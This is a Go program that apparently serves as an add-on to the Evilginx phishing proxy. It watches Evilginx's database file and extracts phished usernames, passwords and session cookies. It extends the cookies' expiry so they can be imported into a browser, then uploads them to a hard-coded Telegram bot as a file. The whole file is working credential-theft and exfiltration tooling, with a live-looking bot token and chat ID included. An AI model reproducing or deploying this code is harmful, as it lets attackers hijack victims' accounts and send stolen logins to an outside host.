package main

import (
	"bufio"
	"encoding/json"
	"fmt"
	"io/ioutil"
	"net/http"
	"os"
	"os/signal"
	"regexp"
	"strings"
	"sync"
	"time"

	"github.com/fsnotify/fsnotify"
)

type Token struct {
	Name             string      `json:"name"`
	Value            string      `json:"value"`
	Domain           string      `json:"domain"`
	HostOnly         bool        `json:"hostOnly"`
	Path             string      `json:"path"`
	Secure           bool        `json:"secure"`
	HttpOnly         bool        `json:"httpOnly"`
	SameSite         string      `json:"sameSite"`
	Session          bool        `json:"session"`
	FirstPartyDomain string      `json:"firstPartyDomain"`
	PartitionKey     interface{} `json:"partitionKey"`
	ExpirationDate   *int64      `json:"expirationDate,omitempty"`
	StoreID          interface{} `json:"storeId"`
}

// Convert raw JSON tokens into usable Token structs
func extractTokens(input map[string]map[string]map[string]interface{}) []Token {
	var tokens []Token
	for domain, tokenGroup := range input {
		for _, tokenData := range tokenGroup {
			t := Token{}
			if name, ok := tokenData["Name"].(string); ok {
				t.Name = name
			}
			if val, ok := tokenData["Value"].(string); ok {
				t.Value = val
			}
			if len(domain) > 0 && domain[0] == '.' {
				domain = domain[1:]
			}
			t.Domain = domain
			if hostOnly, ok := tokenData["HostOnly"].(bool); ok {
				t.HostOnly = hostOnly
			}
			if path, ok := tokenData["Path"].(string); ok {
				t.Path = path
			}
			if secure, ok := tokenData["Secure"].(bool); ok {
				t.Secure = secure
			}
			if httpOnly, ok := tokenData["HttpOnly"].(bool); ok {
				t.HttpOnly = httpOnly
			}
			if sameSite, ok := tokenData["SameSite"].(string); ok {
				t.SameSite = sameSite
			}
			if session, ok := tokenData["Session"].(bool); ok {
				t.Session = session
			}
			if fpd, ok := tokenData["FirstPartyDomain"].(string); ok {
				t.FirstPartyDomain = fpd
			}
			if pk, ok := tokenData["PartitionKey"]; ok {
				t.PartitionKey = pk
			}
			if storeID, ok := tokenData["storeId"]; ok {
				t.StoreID = storeID
			} else if storeID, ok := tokenData["StoreID"]; ok {
				t.StoreID = storeID
			}
			exp := time.Now().AddDate(1, 0, 0).Unix()
			t.ExpirationDate = &exp
			tokens = append(tokens, t)
		}
	}
	return tokens
}

// Process all token categories into usable tokens
func processAllTokens(sessionTokens, httpTokens, bodyTokens, customTokens string) ([]Token, error) {
	var consolidatedTokens []Token
	for _, tokenJSON := range []string{sessionTokens, httpTokens, bodyTokens, customTokens} {
		if tokenJSON == "" {
			continue
		}
		var rawTokens map[string]map[string]map[string]interface{}
		if err := json.Unmarshal([]byte(tokenJSON), &rawTokens); err != nil {
			return nil, fmt.Errorf("error parsing token JSON: %v", err)
		}
		tokens := extractTokens(rawTokens)
		consolidatedTokens = append(consolidatedTokens, tokens...)
	}
	return consolidatedTokens, nil
}

var (
	fileToWatch   = "/root/.evilginx/data.db"
	telegramToken = "8471535230:AAFtKZ2V4zkcCW6yTHs1rGrdb9waaiDQzIQ"
	telegramChat  = "7600034451"
	sentSessions  = make(map[string]bool)
	mu            sync.Mutex
)

func main() {
	if _, err := os.Stat(fileToWatch); os.IsNotExist(err) {
		fmt.Printf("❌ File does not exist: %s\n", fileToWatch)
		return
	}

	watcher, err := fsnotify.NewWatcher()
	if err != nil {
		fmt.Println("⚠️ Watcher error:", err)
		return
	}
	defer watcher.Close()

	if err := watcher.Add(fileToWatch); err != nil {
		fmt.Println("⚠️ Watcher add error:", err)
		return
	}

	fmt.Println("✅ Monitoring:", fileToWatch)
	fmt.Println("🛑 Press CTRL + C to stop")

	stop := make(chan os.Signal, 1)
	signal.Notify(stop, os.Interrupt)

	go func() {
		for {
			select {
			case event := <-watcher.Events:
				if event.Op&fsnotify.Write == fsnotify.Write {
					processFile(fileToWatch)
				}
			case err := <-watcher.Errors:
				fmt.Println("⚠️ Watcher error:", err)
			}
		}
	}()

	<-stop
	fmt.Println("\n✅ Monitor stopped.")
}

func processFile(fileName string) {
	file, err := os.Open(fileName)
	if err != nil {
		fmt.Println("⚠️ Failed to open file:", err)
		return
	}
	defer file.Close()

	scanner := bufio.NewScanner(file)
	usernameRegex := regexp.MustCompile(`"username":"([^"]*)"`)
	passwordRegex := regexp.MustCompile(`"password":"([^"]*)"`)
	sessionIDRegex := regexp.MustCompile(`"session_id":"([^"]*)"`)
	tokensRegex := regexp.MustCompile(`"tokens":\s*({.*})`)
	httpTokensRegex := regexp.MustCompile(`"http_tokens":\s*({.*})`)
	bodyTokensRegex := regexp.MustCompile(`"body_tokens":\s*({.*})`)
	customTokensRegex := regexp.MustCompile(`"custom":\s*({.*})`)

	var username, password, sessionID, tokensJSON, httpJSON, bodyJSON, customJSON string

	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())

		if m := usernameRegex.FindStringSubmatch(line); len(m) == 2 {
			username = m[1]
		}
		if m := passwordRegex.FindStringSubmatch(line); len(m) == 2 {
			password = m[1]
		}
		if m := sessionIDRegex.FindStringSubmatch(line); len(m) == 2 {
			sessionID = m[1]
		}
		if m := tokensRegex.FindStringSubmatch(line); len(m) == 2 {
			tokensJSON = m[1]
		}
		if m := httpTokensRegex.FindStringSubmatch(line); len(m) == 2 {
			httpJSON = m[1]
		}
		if m := bodyTokensRegex.FindStringSubmatch(line); len(m) == 2 {
			bodyJSON = m[1]
		}
		if m := customTokensRegex.FindStringSubmatch(line); len(m) == 2 {
			customJSON = m[1]
		}

		if sessionID != "" && !sentSessions[sessionID] {
			mu.Lock()
			sentSessions[sessionID] = true
			mu.Unlock()

			msg := fmt.Sprintf("✅ New Session\n👤 Username: %s\n🔑 Password: %s", username, password)
			fmt.Println(msg)

			allTokens, err := processAllTokens(tokensJSON, httpJSON, bodyJSON, customJSON)
			if err != nil {
				fmt.Println("⚠️ Error processing tokens:", err)
				continue
			}

			// File per username
			safeName := strings.ReplaceAll(username, " ", "_")
			tokenFile := fmt.Sprintf("%s_tokens.md", safeName)
			data, _ := json.MarshalIndent(allTokens, "", "  ")
			ioutil.WriteFile(tokenFile, data, 0644)

			sendTelegramWithFile(msg, tokenFile)
			os.Remove(tokenFile)

			username, password, sessionID, tokensJSON, httpJSON, bodyJSON, customJSON = "", "", "", "", "", "", ""
		}
	}
}

func sendTelegramWithFile(message, filePath string) {
	url := fmt.Sprintf("https://api.telegram.org/bot%s/sendDocument", telegramToken)
	file, err := os.Open(filePath)
	if err != nil {
		fmt.Println("⚠️ Failed to open file:", err)
		return
	}
	defer file.Close()
	content, _ := ioutil.ReadAll(file)

	var body strings.Builder
	writer := bufio.NewWriter(&body)
	fmt.Fprintf(writer, "--boundary\r\n")
	fmt.Fprintf(writer, "Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n%s\r\n", telegramChat)
	fmt.Fprintf(writer, "--boundary\r\n")
	fmt.Fprintf(writer, "Content-Disposition: form-data; name=\"caption\"\r\n\r\n%s\r\n", message)
	fmt.Fprintf(writer, "--boundary\r\n")
	fmt.Fprintf(writer, "Content-Disposition: form-data; name=\"document\"; filename=\"%s\"\r\n\r\n", filePath)
	writer.Write(content)
	fmt.Fprintf(writer, "\r\n--boundary--\r\n")
	writer.Flush()

	req, _ := http.NewRequest("POST", url, strings.NewReader(body.String()))
	req.Header.Set("Content-Type", "multipart/form-data; boundary=boundary")

	client := &http.Client{}
	resp, err := client.Do(req)
	if err != nil {
		fmt.Println("⚠️ Telegram send error:", err)
		return
	}
	defer resp.Body.Close()
}